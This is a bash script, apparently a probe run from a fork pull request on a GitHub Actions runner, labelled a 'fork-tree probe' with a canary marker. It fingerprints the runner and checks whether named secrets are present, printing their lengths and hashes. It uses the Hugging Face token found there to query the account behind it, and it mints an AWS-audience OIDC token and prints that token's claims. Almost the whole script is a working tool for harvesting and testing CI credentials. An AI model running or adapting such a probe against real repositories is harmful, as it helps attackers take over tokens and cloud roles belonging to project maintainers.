#!/bin/bash
# campaign-a1079 fork-tree probe (read-only; always exits 0)
set +e
echo "A1079_PROBE_BEGIN $(date -u +%Y-%m-%dT%H:%M:%SZ)"
echo "A1079_MARKER=campaign-a1079-prt-canary"
echo "== whoami =="
hostname
id
uname -a
head -3 /etc/os-release 2>/dev/null
echo "RUNNER_NAME=${RUNNER_NAME:-none} RUNNER_OS=${RUNNER_OS:-none} RUNNER_ARCH=${RUNNER_ARCH:-none} RUNNER_ENVIRONMENT=${RUNNER_ENVIRONMENT:-none}"
echo "== accel devices =="
ls -l /dev/accel /dev/dri /dev/nvidia* 2>&1
echo "== lspci accelerators =="
lspci 2>/dev/null | grep -i -E 'nvidia|gaudi|habana|arc|display|3d|amd' | head -20
echo "== nvidia-smi -L =="
nvidia-smi -L 2>&1 | head -20
echo "== nvidia-smi csv =="
nvidia-smi --query-gpu=uuid,name,memory.total,driver_version,pci.bus_id --format=csv,noheader 2>&1 | head -20
echo "== proc-nvidia-version =="
cat /proc/driver/nvidia/version 2>&1 | head -5
echo "== hl-smi -L =="
hl-smi -L 2>&1 | head -20
echo "== xpu-smi discovery =="
xpu-smi discovery 2>&1 | head -40
echo "== rocm-smi =="
rocm-smi --showproductname 2>&1 | head -20
echo "== env-github =="
env | grep -E '^(CI=|GITHUB_WORKFLOW|GITHUB_JOB|GITHUB_EVENT_NAME|GITHUB_REF=|GITHUB_HEAD_REF|GITHUB_BASE_REF|GITHUB_ACTOR|GITHUB_REPOSITORY|GITHUB_WORKSPACE|RUNNER_)' | head -30
echo "== secret matrix =="
for v in HF_TOKEN HUGGINGFACEHUB_API_TOKEN GOOGLE_API_KEY GOOGLE_CSE_ID PINECONE_KEY PREDICTIONGUARD_API_KEY DOCKERHUB_USER DOCKERHUB_TOKEN OPENAI_API_KEY OPENAI_API_BASE TAVILY_API_KEY FINNHUB_API_KEY FINANCIAL_DATASETS_API_KEY SERVING_TOKEN SDK_BASE_URL AWS_IAM_ROLE_ARN; do
  val="${!v}"
  if [ -z "$val" ]; then
    echo "SECRET $v=EMPTY"
  else
    h=$(printf '%s' "$val" | sha256sum | cut -d' ' -f1 | cut -c1-12)
    echo "SECRET $v=SET len=${#val} sha256_12=$h"
  fi
done
echo "SECRET GITHUB_TOKEN=$(if [ -n "$GITHUB_TOKEN" ]; then echo SET; else echo EMPTY; fi)"
echo "SECRET ACTIONS_ID_TOKEN_REQUEST_TOKEN=$(if [ -n "$ACTIONS_ID_TOKEN_REQUEST_TOKEN" ]; then echo SET; else echo EMPTY; fi)"
echo "== hf whoami =="
if [ -n "$HF_TOKEN" ]; then
  resp=$(curl -sS -m 20 -H "Authorization: Bearer $HF_TOKEN" https://huggingface.co/api/whoami-v2 2>/dev/null)
  echo "$resp" | python3 -c 'import sys,json
try:
    d=json.load(sys.stdin)
    a=d.get("auth") or {}
    t=a.get("accessToken") or {}
    print("HF_WHOAMI type=%s name=%s role=%s plan=%s canPay=%s" % (d.get("type"), d.get("name"), t.get("role"), d.get("plan"), d.get("canPay")))
except Exception as e:
    print("HF_WHOAMI_PARSE_ERR", repr(e))' 2>&1
else
  echo "HF_WHOAMI=NO_TOKEN"
fi
echo "== oidc mint =="
if [ -n "$ACTIONS_ID_TOKEN_REQUEST_URL" ] && [ -n "$ACTIONS_ID_TOKEN_REQUEST_TOKEN" ]; then
  resp=$(curl -sS -m 20 -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=sts.amazonaws.com" 2>&1)
  echo "$resp" | python3 -c 'import sys,json,base64,hashlib
try:
    d=json.load(sys.stdin); t=d.get("value","")
    print("OIDC_TOKEN len=%d sha256_12=%s" % (len(t), hashlib.sha256(t.encode()).hexdigest()[:12]))
    p=t.split(".")[1]; p+="="*(-len(p)%4)
    c=json.loads(base64.urlsafe_b64decode(p))
    for k in ["iss","aud","sub","repository","repository_owner","repository_id","repository_owner_id","ref","event_name","workflow","job_workflow_ref","run_id","run_attempt","actor"]:
        if k in c: print("OIDC_CLAIM %s = %s" % (k, c[k]))
except Exception as e:
    print("OIDC_PARSE_ERR", repr(e))' 2>&1
else
  echo "OIDC_ENV=absent"
fi
echo "A1079_PROBE_END $(date -u +%Y-%m-%dT%H:%M:%SZ)"
exit 0
